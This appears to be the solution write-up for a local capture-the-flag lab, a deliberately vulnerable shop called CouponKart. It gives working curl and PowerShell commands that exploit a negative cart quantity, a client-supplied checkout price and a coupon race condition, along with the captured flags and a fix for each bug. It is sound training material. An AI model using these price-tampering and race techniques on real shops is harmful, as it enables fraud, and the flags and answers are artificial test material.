# CouponKart — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution couponkart`.

Start with `bountylab start couponkart`, open `http://127.0.0.1:18093` and sign
in as `alice@test.local / Alice#2026`.

```powershell
curl.exe -s -c ck.txt -o NUL -X POST http://127.0.0.1:18093/login -d "email=alice@test.local&password=Alice%232026"
```

The flags appear in your **orders** list (and in `/api/coupons` for the race).

---

## 1. `negative-quantity` (high, CWE-840, 350 points)

**Root cause:** `/cart/add` accepts any number as quantity, so the cart
total can go negative - and checkout takes the price from the form.

```powershell
curl.exe -s -b ck.txt -o NUL -X POST http://127.0.0.1:18093/cart/add -d "productId=1&qty=-100"
# the checkout form now shows a negative payable amount; post it:
curl.exe -s -b ck.txt -o NUL -X POST http://127.0.0.1:18093/checkout -d "price=-495"
curl.exe -s -b ck.txt http://127.0.0.1:18093/ | Select-String "FLAG"
```

```
FLAG{n3g4t1v3_qu4nt1ty_cr3d1ts_y0ur_b4l4nc3}
```

**Fix:** validate quantities (`1 <= qty <= stock`) and recompute totals
server-side.

---

## 2. `client-price` (critical, CWE-602, 450 points)

**Root cause:** the checkout endpoint charges `req.body.price` - the value
the browser submits in a hidden field.

```powershell
curl.exe -s -b ck.txt -o NUL -X POST http://127.0.0.1:18093/cart/add -d "productId=5&qty=1"
curl.exe -s -b ck.txt -o NUL -X POST http://127.0.0.1:18093/checkout -d "price=1"
curl.exe -s -b ck.txt http://127.0.0.1:18093/ | Select-String "FLAG"
```

```
FLAG{cl13nt_s3nt_pr1c3_1s_trust3d}
```

**Fix:** never trust the client for amounts: recompute the total from the
server-side cart.

---

## 3. `coupon-race` (high, CWE-362, 400 points)

**Root cause:** `/cart/coupon` checks `usesLeft`, waits (setTimeout), then
decrements - parallel requests all pass the check.

```powershell
$edge = "http://127.0.0.1:18093/cart/coupon"
$procs = 1..10 | ForEach-Object { Start-Process -FilePath "curl.exe" -ArgumentList @('-s','-b','ck.txt','-o','NUL','-X','POST',$edge,'-d','code=WELCOME10') -NoNewWindow -PassThru }
$procs | Wait-Process
curl.exe -s -b ck.txt http://127.0.0.1:18093/api/coupons
```

```
FLAG{c0up0n_r4c3_st4cks_th3_d1sc0unt}
```

**Fix:** do the check and the decrement atomically (a database update with a
condition, a lock, or a transaction), and make coupon redemption idempotent.

---

## Flags

Submit each with `bountylab submit couponkart <flag>`.
